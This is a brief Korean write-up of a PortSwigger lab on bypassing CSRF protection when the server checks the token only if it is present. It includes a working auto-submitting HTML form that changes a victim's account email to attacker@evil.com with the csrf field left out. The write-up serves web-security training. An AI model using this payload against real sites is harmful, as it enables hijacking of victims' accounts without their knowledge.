# 토큰 검증이 토큰 존재 여부에 따라 달라지는 CSRF

- 원문: [Lab](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-token-being-present)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

토큰이 '있을 때만' 검증됨. 토큰 파라미터를 아예 제거해 우회.

## 풀이

폼에서 csrf 필드를 빼고 전송.

```
<form action="https://VICTIM/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
</form><script>document.forms[0].submit()</script>
```

## 포인트

- 토큰 유무에 따라 검증을 건너뛰는 결함.
